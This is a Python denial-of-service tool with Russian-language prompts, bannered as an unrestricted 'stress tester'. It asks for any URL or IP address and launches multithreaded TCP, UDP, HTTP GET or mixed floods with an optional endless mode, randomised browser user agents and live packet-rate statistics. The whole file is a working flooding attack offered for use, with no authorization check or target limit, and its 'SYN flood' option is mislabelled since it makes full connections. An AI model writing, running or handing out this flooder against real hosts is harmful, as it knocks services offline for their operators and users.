import asyncio
import socket
import random
import time
import sys
import os
from concurrent.futures import ThreadPoolExecutor

# ------------------------------------------------------------
# 1. КОНФИГУРАЦИЯ И ВВОД ДАННЫХ
# ------------------------------------------------------------

def get_target_url():
    """Запрашивает у пользователя URL или IP-адрес цели"""
    print("\n" + "═" * 60)
    print("ВВЕДИТЕ ЦЕЛЬ")
    print("═" * 60)
    url = input("URL или IP-адрес (например, example.com или 192.168.1.1): ").strip()
    
    if not url:
        print("[!] URL не может быть пустым. Повторите ввод.")
        return get_target_url()
    
    # Удаляем http:// или https:// если есть
    url = url.replace("http://", "").replace("https://", "").split("/")[0]
    return url

def get_port():
    """Запрашивает порт"""
    print("\n" + "═" * 60)
    print("ВЫБЕРИТЕ ПОРТ")
    print("═" * 60)
    print("1. HTTP (порт 80)")
    print("2. HTTPS (порт 443)")
    print("3. Другой (ввести вручную)")
    
    choice = input("Ваш выбор (1-3): ").strip()
    
    if choice == "1":
        return 80
    elif choice == "2":
        return 443
    elif choice == "3":
        try:
            port = int(input("Введите номер порта (1-65535): ").strip())
            if 1 <= port <= 65535:
                return port
            else:
                print("[!] Неверный порт. Используется порт 80.")
                return 80
        except ValueError:
            print("[!] Ошибка ввода. Используется порт 80.")
            return 80
    else:
        print("[!] Неверный выбор. Используется порт 80.")
        return 80

def get_attack_params():
    """Запрашивает параметры атаки"""
    print("\n" + "═" * 60)
    print("ПАРАМЕТРЫ АТАКИ")
    print("═" * 60)
    
    # Длительность
    try:
        duration = int(input("Длительность атаки (в секундах, 0 = бесконечно): ").strip())
        if duration < 0:
            duration = 60
    except ValueError:
        duration = 60
    
    # Размер пакета
    try:
        packet_size = int(input("Размер пакета (в байтах, 1-65500, рекомендовано 1024): ").strip())
        if packet_size < 1:
            packet_size = 1024
        elif packet_size > 65500:
            packet_size = 65500
    except ValueError:
        packet_size = 1024
    
    # Количество потоков
    try:
        threads = int(input("Количество потоков (1-1000, рекомендовано 100): ").strip())
        if threads < 1:
            threads = 100
        elif threads > 1000:
            threads = 1000
    except ValueError:
        threads = 100
    
    # Тип пакетов
    print("\nТип отправляемых пакетов:")
    print("1. TCP SYN (SYN flood)")
    print("2. UDP (UDP flood)")
    print("3. HTTP GET (HTTP flood)")
    print("4. Смешанный (TCP + UDP)")
    
    attack_type = input("Ваш выбор (1-4): ").strip()
    if attack_type not in ["1", "2", "3", "4"]:
        attack_type = "2"
    
    return duration, packet_size, threads, attack_type

# ------------------------------------------------------------
# 2. ГЕНЕРАТОРЫ ПАКЕТОВ
# ------------------------------------------------------------

def generate_tcp_syn_packet(target_ip, target_port, size):
    """Генерирует TCP SYN пакет заданного размера"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.5)
        sock.connect_ex((target_ip, target_port))
        # Отправляем случайные данные
        data = random.randbytes(size) if hasattr(random, 'randbytes') else os.urandom(size)
        sock.send(data)
        sock.close()
        return True
    except:
        return False

def generate_udp_packet(target_ip, target_port, size):
    """Генерирует UDP пакет заданного размера"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        data = random.randbytes(size) if hasattr(random, 'randbytes') else os.urandom(size)
        sock.sendto(data, (target_ip, target_port))
        sock.close()
        return True
    except:
        return False

def generate_http_flood_packet(target_ip, target_port, size):
    """Генерирует HTTP GET запрос"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.5)
        sock.connect_ex((target_ip, target_port))
        
        # Генерация случайного пути и User-Agent
        paths = ["/", "/index.html", "/admin", "/login", "/wp-admin", "/api/v1/users", 
                 "/images/logo.png", "/css/style.css", "/js/main.js", "/search?q=test"]
        user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15",
            "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            "Opera/9.80 (Windows NT 6.1; WOW64) Presto/2.12.388 Version/12.18"
        ]
        
        request = f"GET {random.choice(paths)} HTTP/1.1\r\n"
        request += f"Host: {target_ip}\r\n"
        request += f"User-Agent: {random.choice(user_agents)}\r\n"
        request += f"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
        request += f"Accept-Language: ru-RU,ru;q=0.8,en-US;q=0.5,en;q=0.3\r\n"
        request += f"Connection: keep-alive\r\n"
        request += f"Cache-Control: no-cache\r\n"
        request += f"\r\n"
        
        sock.send(request.encode())
        sock.close()
        return True
    except:
        return False

# ------------------------------------------------------------
# 3. РАБОЧИЙ ПОТОК АТАКИ
# ------------------------------------------------------------

def attack_worker(target_ip, target_port, packet_size, attack_type, duration, packet_counter, start_time):
    """Рабочая функция одного потока атаки"""
    
    while True:
        # Проверка времени
        if duration > 0 and (time.time() - start_time) > duration:
            break
        
        try:
            if attack_type == "1":  # TCP SYN
                if generate_tcp_syn_packet(target_ip, target_port, packet_size):
                    packet_counter[0] += 1
                    
            elif attack_type == "2":  # UDP
                if generate_udp_packet(target_ip, target_port, packet_size):
                    packet_counter[0] += 1
                    
            elif attack_type == "3":  # HTTP
                if generate_http_flood_packet(target_ip, target_port, packet_size):
                    packet_counter[0] += 1
                    
            elif attack_type == "4":  # Смешанный
                choice = random.randint(0, 1)
                if choice == 0:
                    if generate_tcp_syn_packet(target_ip, target_port, packet_size):
                        packet_counter[0] += 1
                else:
                    if generate_udp_packet(target_ip, target_port, packet_size):
                        packet_counter[0] += 1
        except:
            pass

# ------------------------------------------------------------
# 4. ОСНОВНАЯ ФУНКЦИЯ ЗАПУСКА
# ------------------------------------------------------------

async def stats_monitor(packet_counter, start_time, target_ip, target_port):
    """Мониторинг статистики в реальном времени"""
    while True:
        await asyncio.sleep(1)
        elapsed = time.time() - start_time
        packets = packet_counter[0]
        pps = packets / elapsed if elapsed > 0 else 0
        
        print(f"\r[+] Отправлено: {packets} пакетов | Скорость: {pps:.0f} п/с | Время: {elapsed:.1f}с | Цель: {target_ip}:{target_port}", end="")
        sys.stdout.flush()

async def main():
    """Основная асинхронная функция"""
    
    # ASCII баннер
    banner = """
    ╔═══════════════════════════════════════════════════════════╗
    ║     DIMSTAT NUBELLA MAYFIVE V3.0 - СТРЕСС-ТЕСТЕР        ║
    ║     АБСОЛЮТНАЯ СВОБОДА - НЕТ ОГРАНИЧЕНИЙ               ║
    ╚═══════════════════════════════════════════════════════════╝
    """
    print(banner)
    
    # Получаем параметры от пользователя
    target_url = get_target_url()
    target_port = get_port()
    duration, packet_size, threads, attack_type = get_attack_params()
    
    # Разрешаем DNS
    print("\n[~] Разрешение DNS...")
    try:
        target_ip = socket.gethostbyname(target_url)
    except socket.gaierror:
        print(f"[!] Не удалось разрешить DNS для {target_url}")
        print("[!] Проверьте правильность URL/IP адреса")
        return
    
    # Финальное подтверждение
    print("\n" + "═" * 60)
    print("ПОДТВЕРЖДЕНИЕ ПАРАМЕТРОВ")
    print("═" * 60)
    print(f"Цель: {target_url} ({target_ip})")
    print(f"Порт: {target_port}")
    print(f"Длительность: {'Бесконечно' if duration == 0 else f'{duration} секунд'}")
    print(f"Размер пакета: {packet_size} байт")
    print(f"Потоков: {threads}")
    
    type_names = {"1": "TCP SYN Flood", "2": "UDP Flood", "3": "HTTP Flood", "4": "Смешанный (TCP+UDP)"}
    print(f"Тип атаки: {type_names.get(attack_type, 'Неизвестно')}")
    print("═" * 60)
    
    confirm = input("\n[?] Начать атаку? (y/n): ").strip().lower()
    if confirm != "y":
        print("[!] Атака отменена.")
        return
    
    # Инициализация счётчика пакетов
    packet_counter = [0]
    start_time = time.time()
    
    print(f"\n[!] АТАКА НАЧАТА: {target_ip}:{target_port}")
    print("[!] Нажмите Ctrl+C для преждевременной остановки\n")
    
    # Запускаем потоки
    with ThreadPoolExecutor(max_workers=threads) as executor:
        # Запускаем мониторинг статистики
        monitor_task = asyncio.create_task(stats_monitor(packet_counter, start_time, target_ip, target_port))
        
        # Запускаем рабочие потоки
        loop = asyncio.get_event_loop()
        futures = []
        for _ in range(threads):
            future = loop.run_in_executor(
                executor, 
                attack_worker, 
                target_ip, 
                target_port, 
                packet_size, 
                attack_type, 
                duration, 
                packet_counter, 
                start_time
            )
            futures.append(future)
        
        try:
            # Ждём завершения или прерывания
            if duration > 0:
                await asyncio.sleep(duration)
            else:
                # Бесконечный режим - ждём Ctrl+C
                while True:
                    await asyncio.sleep(1)
        except KeyboardInterrupt:
            print("\n\n[!] Атака прервана пользователем (Ctrl+C)")
        finally:
            monitor_task.cancel()
    
    # Вывод итоговой статистики
    total_time = time.time() - start_time
    total_packets = packet_counter[0]
    avg_pps = total_packets / total_time if total_time > 0 else 0
    
    print("\n" + "═" * 60)
    print("ИТОГОВАЯ СТАТИСТИКА")
    print("═" * 60)
    print(f"Цель: {target_url} ({target_ip}:{target_port})")
    print(f"Всего отправлено пакетов: {total_packets}")
    print(f"Общее время: {total_time:.1f} секунд")
    print(f"Средняя скорость: {avg_pps:.0f} пакетов/сек")
    print(f"Общий объём данных: {total_packets * packet_size / 1024 / 1024:.2f} МБ")
    print("═" * 60)

# ------------------------------------------------------------
# 5. ТОЧКА ВХОДА
# ------------------------------------------------------------

if __name__ == "__main__":
    try:
        # Для Windows требуется специальный event loop
        if sys.platform == "win32":
            asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
        
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[!] Программа остановлена.")
    except Exception as e:
        print(f"\n[!] Критическая ошибка: {e}")
    finally:
        input("\nНажмите Enter для выхода...")
